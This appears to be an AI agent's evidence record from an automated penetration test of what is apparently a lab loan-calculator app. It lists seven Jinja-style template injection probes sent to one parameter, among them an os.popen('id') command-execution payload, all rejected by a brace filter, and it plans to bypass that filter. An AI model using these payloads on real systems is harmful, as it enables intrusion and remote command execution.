# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 7探针全部确认被字符级过滤拦截，无关键字差异化行为

## Params

```json
{"@action":"output_evidence","evidence":"## 新增事实：关键字黑名单探测结果\n\n对 /total_loan_payments principal 参数发送7个含{{}}的关键字探针，全部返回 HTTP 400 \"GET parameter `principal` contains forbidden characters.\"：\n\n| # | 探针 | 状态码 | 响应体 |\n|---|------|--------|--------|\n| 1 | `{{config}}` | 400 | forbidden characters |\n| 2 | `{{self.__class__}}` | 400 | forbidden characters |\n| 3 | `{{''.__class__}}` | 400 | forbidden characters |\n| 4 | `{{''.__class__.__mro__}}` | 400 | forbidden characters |\n| 5 | `{{''.__class__.__mro__[1].__subclasses__()}}` | 400 | forbidden characters |\n| 6 | `{{lipsum.__globals__}}` | 400 | forbidden characters |\n| 7 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` | 400 | forbidden characters |\n\n### 结论\n- 过滤器不存在关键字级黑名单（如单独拦截 config/subclasses/popen 等），所有探针返回完全相同的错误消息与状态码。\n- 拦截机制为纯字符级：仅检测输入中是否包含 `{` 和 `}`，命中即返回 400，不区分内部内容。\n- 绕过策略必须完全避免字面花括号字符，不能依赖关键字替换或编码。","human_readable_thought":"7探针全部确认被字符级过滤拦截，无关键字差异化行为","identifier":"keyword_blacklist_all_blocked","next_movements":[{"id":"keyword_blacklist_probe","op":"done"}],"server_name":""}
```

